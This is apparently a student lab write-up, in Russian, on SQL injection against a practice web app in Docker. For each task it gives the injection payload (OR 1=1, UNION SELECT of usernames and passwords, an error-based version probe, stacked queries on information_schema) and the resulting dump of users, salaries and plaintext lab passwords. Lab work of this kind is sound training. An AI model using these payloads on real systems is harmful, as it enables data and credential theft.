# SQL инъекция

Данный документ описывает лабораторную работу по изучению SQL-инъекций. В рамках работы будут анализировать уязвимости веб-приложения, развернутого в Docker-контейнере, и применение методов эксплуатации уязвимостей.

## Задания

1. Все пользователи и их зарплаты: ' OR 1=1 #
- james_kirk: 25000 
- mr_spock: 99000
- leonard_mccoy: 45000
- nyota_uhura: 39000
- montgomery_scott:1250
- hiraku_sulu: 3500
- pavel_chekov: 2500

2. Версия MySQL: ' AND UUID_TO_BIN(version())='1
- 8.3.0

3. Пароли всех пользователей: ' UNION SELECT username, password FROM users #
- james_kirk: kobayashi_maru
- mr_spock: 0nlyL0g!c
- leonard_mccoy: hesDEADjim!
- nyota_uhura: StarShine
- montgomery_scott: ScottyDoesntKnow
- hiraku_sulu: parking-break-on
- pavel_chekov: 99victorvictor2

4. Текущий пользователь БД: ' UNION ALL SELECT USER(), SLEEP(5) #
- john_harrison@172.18.0.3

5. Имена таблиц: ' OR 1=1; SELECT table_name FROM information_schema.tables #
- ADMINISTRABLE_ROLE_AUTHORIZATIONS
- APPLICABLE_ROLES
- CHARACTER_SETS
- CHECK_CONSTRAINTS
- COLLATIONS
- COLLATION_CHARACTER_SET_APPLICABILITY
- COLUMNS
- COLUMNS_EXTENSIONS
- COLUMN_PRIVILEGES
- COLUMN_STATISTICS
- ENABLED_ROLES
- ENGINES
- EVENTS
- FILES
- INNODB_BUFFER_PAGE
- INNODB_BUFFER_PAGE_LRU
- INNODB_BUFFER_POOL_STATS
- INNODB_CACHED_INDEXES
- INNODB_CMP
- INNODB_CMPMEM
- INNODB_CMPMEM_RESET
- INNODB_CMP_PER_INDEX
- INNODB_CMP_PER_INDEX_RESET
- INNODB_CMP_RESET
- INNODB_COLUMNS
- INNODB_DATAFILES
- INNODB_FIELDS
- INNODB_FOREIGN
- INNODB_FOREIGN_COLS
- INNODB_FT_BEING_DELETED
- INNODB_FT_CONFIG
- INNODB_FT_DEFAULT_STOPWORD
- INNODB_FT_DELETED
- INNODB_FT_INDEX_CACHE
- INNODB_FT_INDEX_TABLE
- INNODB_INDEXES
- INNODB_METRICS
- INNODB_SESSION_TEMP_TABLESPACES
- INNODB_TABLES
- INNODB_TABLESPACES
- INNODB_TABLESPACES_BRIEF
- INNODB_TABLESTATS
- INNODB_TEMP_TABLE_INFO
- INNODB_TRX
- INNODB_VIRTUAL
- KEYWORDS
- KEY_COLUMN_USAGE
- OPTIMIZER_TRACE
- PARAMETERS
- PARTITIONS
- PLUGINS
- PROCESSLIST
- PROFILING
- REFERENTIAL_CONSTRAINTS
- RESOURCE_GROUPS
- ROLE_COLUMN_GRANTS
- ROLE_ROUTINE_GRANTS
- ROLE_TABLE_GRANTS
- ROUTINES
- SCHEMATA
- SCHEMATA_EXTENSIONS
- SCHEMA_PRIVILEGES
- STATISTICS
- ST_GEOMETRY_COLUMNS
- ST_SPATIAL_REFERENCE_SYSTEMS
- ST_UNITS_OF_MEASURE
- TABLES
- TABLESPACES
- TABLESPACES_EXTENSIONS
- TABLES_EXTENSIONS
- TABLE_CONSTRAINTS
- TABLE_CONSTRAINTS_EXTENSIONS
- TABLE_PRIVILEGES
- TRIGGERS
- USER_ATTRIBUTES
- USER_PRIVILEGES
- VIEWS
- VIEW_ROUTINE_USAGE
- VIEW_TABLE_USAGE
- users
- global_status
- global_variables
- persisted_variables
- processlist
- session_account_connect_attrs
- session_status
- session_variables
- variables_info

6. список столбцов users таблицы: ' OR 1=1; SHOW COLUMNS FROM users #
- username	
- first_name	
- last_name		
- password		
- salary